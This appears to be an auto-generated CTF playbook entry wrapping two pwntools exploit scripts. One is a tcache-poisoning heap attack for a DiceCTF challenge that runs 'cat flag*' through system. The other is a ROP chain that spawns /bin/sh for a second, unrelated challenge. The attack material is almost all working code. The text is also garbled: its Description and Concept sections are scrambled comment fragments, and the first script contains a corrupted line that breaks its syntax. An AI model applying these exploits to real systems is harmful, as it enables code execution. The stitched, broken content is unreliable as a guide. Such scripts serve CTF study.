# working.exploit.remote.unreliable.but.sometimes.works

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-45065035274C2868`
> Repository: nobodyisnobody/write-ups
> Original path: DiceCTF@HOPE.2022/pwn/catastrophe/working.exploit.remote.unreliable.but.sometimes.works.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/DiceCTF@HOPE.2022/pwn/catastrophe/working.exploit.remote.unreliable.but.sometimes.works.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** DiceCTF@HOPE.2022
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- context.terminal = ["tmux", "splitw", "-h"] change -l0 to -l1 for more gadgets onegadgets = one_gadget(libc.path, libc.address) shortcuts # return data between d1 and d2

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- context.terminal = ["tmux", "splitw", "-h"] change -l0 to -l1 for more gadgets onegadgets = one_gadget(libc.path, libc.address) shortcuts # return data between d1 and d2

## Objective

Use the documented working.exploit.remote.unreliable.but.sometimes.works script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit.remote.unreliable.but.sometimes.works
- binary_exploitation
- Python
- Docker
- working.exploit

## Tools

python, pwntools, gdb, file, docker

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- context.terminal = ["tmux", "splitw", "-h"] change -l0 to -l1 for more gadgets onegadgets = one_gadget(libc.path, libc.address)

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit.remote.unreliable.but.sometimes.works

Run the documented working.exploit.remote.unreliable.but.sometimes.works script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.terminal = ['xfce4-terminal', '--title=GDB-Pwn', '--zoom=0', '--geometry=128x98+1100+0', '-e']
#context.terminal = ["tmux", "splitw", "-h"]
context.log_level = 'info'

exe = ELF("./catastrophe")
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")
ld = ELF("./ld-linux-x86-64.so.2")

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l1', filename]).decode().split(' ')]
#onegadgets = one_gadget(libc.path, libc.address)

rop = ROP(exe)

if args.REMOTE:
  host, port = "mc.ax", "31273"
if args.DOCKER:
  host, port = "127.0.0.1", "5000"

if args.REMOTE or args.DOCKER:
  p = remote(host,port)
else:
  if args.GDB:
    p = gdb.debug([exe.path], gdbscript = '''
    source ~/gdb.plugins/gef/gef.py
    gef config context.show_opcodes_size 9
    gef config context.libc_args True
    gef config context.libc_args_path  ~/gdb.plugins/gef-extras/glibc-function-args/
#    set debug-file-directory ~/gdb.plugins/glibc-all-in-one/libs/2.35-0ubuntu3_amd64/.debug
    c
     ''')
  else:
    p = process([exe.path])

def alloc(idx,size,data):
  p.sendlineafter('> ', '1')
  p.sendlineafter('Index?\n', str(idx))
  p.sendlineafter('Size?\n', str(size))
  p.sendlineafter('content: ', data)

def free(idx):
  p.sendlineafter('> ', '2')
  p.sendlineafter('Index?\n', str(idx))

def view(idx):
  p.sendlineafter('> ', '3')
  p.sendlineafter('Index?\n', str(idx))

payload = ''
for i in range(9):
  payload += '1\n'+str(i)+'\n512\nA\n'

for i in range(8):
  payload += '2\n'+str(i)+'\n'
p.sendafter('> ', payload)

p.recv()
p.sendline('3')
p.sendlineafter('Index?\n', '0')

p.recvuntil(b'\x3e\x20',drop=True)
heap = u64(p.recvuntil('\n', drop=True).ljust(8,'\x00'))  ', payload)
p.recv()

p.sendline('2')
p.sendlineafter('Index?\n', '7')
#free(7)
free(8)
free(7)

for i in range(7):
  alloc(0,0x28,'B')

alloc(0,0x28,p64((libc.address + 0x219090) ^ ((heap+0x1260)>>12)) + p64(heap+0x10))
alloc(1,0x28, '0')
alloc(2,0x28, 'cat flag*;echo PIPO\x00')
alloc(3,0x28,p64(libc.address+0x19f1c0)+ p64(libc.sym['system']))

p.clean(timeout=2)
# now puts , will call system , because we modify got entry callex by puts (strlen), so execute command in chunk 2
p.sendline('3')
p.clean()
p.sendline('2')
print(p.recvuntil('PIPO',drop=True))
p.close()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- context.terminal = ["tmux", "splitw", "-h"] change -l0 to -l1 for more gadgets onegadgets = one_gadget(libc.path, libc.address) shortcuts # return data between d1 and d2

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.terminal = ['xfce4-terminal', '--title=GDB-Pwn', '--zoom=0', '--geometry=128x98+2900+0', '-e']
#context.terminal = ["tmux", "splitw", "-h"]
context.log_level = 'info'

exe = ELF("pureland")

# change -l0 to -l1 for more gadgets
def one_gadget(filename, base_addr=0):
  return [(int(i)+base_addr) for i in subprocess.check_output(['one_gadget', '--raw', '-l0', filename]).decode().split(' ')]
#onegadgets = one_gadget(libc.path, libc.address)

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

host, port = "f-u-hetzner-challs.ifctf.fibonhack.it", "10013"

if args.REMOTE:
  p = remote(host,port)
elif args.DOCKER:
  p = remote('127.0.0.1', 5000)
else:
  p = process([exe.path])

sla(':\n', '1')
sla(': \n', '0')
sla(': \n', '3735928559')
sla(':\n', '3')

sla(':\n', '2')
sla(': \n', '19')
heap = int(rcu('is ','\n'),10)
logleak('heap at', heap)

# gadgets
leave_ret = 0x00000000004b51ff # leave; ret
pop_rax = 0x00000000004757f5 # pop rax ; add r14b, r14b ; ret
syscall = 0x000000000044b977 # syscall;
pop3 = 0x00000000004848f4 # pop rbp ; pop r12 ; pop r13 ; ret

offset = 0x1690

payload = b'\x00'*8+p64(leave_ret)
payload += p64(pop3)+p64(0)+p64(0)+p64(0)+p64(heap+(offset-0x80)+8)+p64(heap+(offset-0x80)+0x40)+b'/bin/sh\x00'+p64(pop_rax)+p64(59)+p64(0)*2+p64(syscall)
payload += b'\x00'

# write our payload on heap
for i in range(len(payload)>>3):
  print(str( (offset+(i*8))>>3))
  sla(':\n', '1')
  sla(': \n', str((offset+(i*8))>>3))
  sla(': \n', str(u64(payload[(i*8):(i*8)+8])))

# function that we will abuse to have code execution , execve('/bin/sh', 0, 0)
'''
> 0x000000000043ad3b:	mov    rcx,QWORD PTR [rbx+0xf]
   0x000000000043ad3f:	mov    rdx,QWORD PTR [rbx+0x17]
   0x000000000043ad43:	mov    rsi,QWORD PTR [rbx+0x27]
   0x000000000043ad47:	mov    rdi,QWORD PTR [rbx+0x37]
   0x000000000043ad4b:	mov    r8,QWORD PTR [rbx+0x47]
   0x000000000043ad4f:	mov    r9,QWORD PTR [rbx+0x4f]
   0x000000000043ad53:	mov    r10,QWORD PTR [rbx+0x67]
   0x000000000043ad57:	mov    rbx,QWORD PTR [rbx+0x2f]
   0x000000000043ad5b:	mov    QWORD PTR [rbp-0x38],rcx
   0x000000000043ad5f:	mov    QWORD PTR [rbp-0x30],rdx
   0x000000000043ad63:	mov    QWORD PTR [rbp-0x28],rsi
   0x000000000043ad67:	mov    QWORD PTR [rbp-0x20],rdi
   0x000000000043ad6b:	mov    QWORD PTR [rbp-0x18],r8
   0x000000000043ad6f:	mov    QWORD PTR [rbp-0x10],r9
   0x000000000043ad73:	mov    QWORD PTR [rbp-0x8],r10
   0x000000000043ad77:	mov    QWORD PTR [rbp+0x0],rax
   0x000000000043ad7b:	add    rbp,0xffffffffffffffc0
   0x000000000043ad7f:	test   bl,0x7
   0x000000000043ad82:	jne    0x43ad98
   0x000000000043ad84:	jmp    QWORD PTR [rbx]
'''
if args.GDB:
  pause()

# different offset in docker or local
if args.REMOTE or args.DOCKER:
  off = 345*8
else:
  off = 389*8

sla(':\n', '1')
sla(': \n', str((off)>>3))
sla(': \n', str(heap+(offset-0x80)+1))

p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `DiceCTF@HOPE.2022/pwn/catastrophe/working.exploit.remote.unreliable.but.sometimes.works.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/DiceCTF@HOPE.2022/pwn/catastrophe/working.exploit.remote.unreliable.but.sometimes.works.py
- Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/ifctf.fibonhack.CTF.2023/pwn/pureland/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
